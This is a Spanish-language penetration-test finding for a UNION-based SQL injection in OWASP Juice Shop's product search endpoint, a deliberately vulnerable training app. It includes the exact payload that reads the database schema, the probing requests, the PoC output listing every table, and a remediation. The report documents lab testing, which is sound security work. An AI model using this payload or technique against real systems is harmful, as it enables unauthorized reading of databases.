---
type: finding
target: juice-shop
slug: 02-sqli-search
class: sqli
owasp: A03:2021 Injection
challenge: Database Schema
severity: High
status: valid
created: 2026-12-22
---

# SQLi UNION en la búsqueda de productos

## Resumen
El parámetro `q` se concatena dentro de `((name LIKE '%...%' OR description LIKE '%...%') AND ...)`. Un `UNION` añade filas de otras tablas a la respuesta.

## Ubicación
- **Endpoint:** `GET /rest/products/search`
- **Parámetro / campo:** q
- **Precondición:** ninguna

## Pasos de reproducción
Con Juice Shop v20.5.0 en `http://localhost:3000`:
```bash
bash Projects/juice-shop/findings/poc/02-sqli-search.sh
```

Petición clave:
```http
GET /rest/products/search?q=<payload codificado> HTTP/1.1
Host: localhost:3000
```

**Payload:**
```text
zzz')) UNION SELECT '1','2','3',name,'5',sql,NULL,'8','9','10' FROM sqlite_master WHERE sql IS NOT NULL--
```

## Evidencia
Salida real de la PoC (`evidencia/02-sqli-search.txt`):
```text
CONTROL zzz')) OR 1=2-- -> 0 filas
ORACULO zzz')) OR 1=1-- -> 56 filas
COLUMNAS ORDER BY 10 -> 200, ORDER BY 11 -> 500
ATAQUE  tablas: Addresses, BasketItems, Baskets, Captchas, Cards, ChallengeDependencies, Challenges, Complaints, Deliveries, Feedbacks, Hints, ImageCaptchas, Memories, Passkeys, PrivacyRequests, Products, Quantities, Recycles, SecurityAnswers, SecurityQuestions, Users, Wallets, sqlite_sequence
RETO Database Schema: RESUELTO
```
- **Caido:** petición 459, registrada en la pestaña Findings.
- Al reproducirlo con `PROXY`, filtra tus peticiones con `req.raw.cont:"wapt-02"`.

## Impacto
Lectura del esquema completo sin autenticación. La misma técnica permitiría leer otras tablas; no se extrajeron datos de usuarios.

## Qué no funciona
- `ORDER BY 11` falla y `ORDER BY 10` funciona: la consulta tiene 10 columnas en v20.5.0.
- La entrada se corta a 200 caracteres.
- La columna 7 se deja en `NULL`: la app la procesa como JSON si es texto.

## Por qué funciona
Hay que cerrar la comilla **y** los dos paréntesis (`'))`) para que el SQL sea válido. `UNION` exige el mismo número de columnas; por eso se cuentan antes con `ORDER BY`.

## Remediación
Consultas parametrizadas y errores genéricos al cliente.

## Validación
VERDICT: VALID
SEVERITY: High
CONFIDENCE: high
REASONING: Reproducido por el revisor con peticiones propias y control negativo.
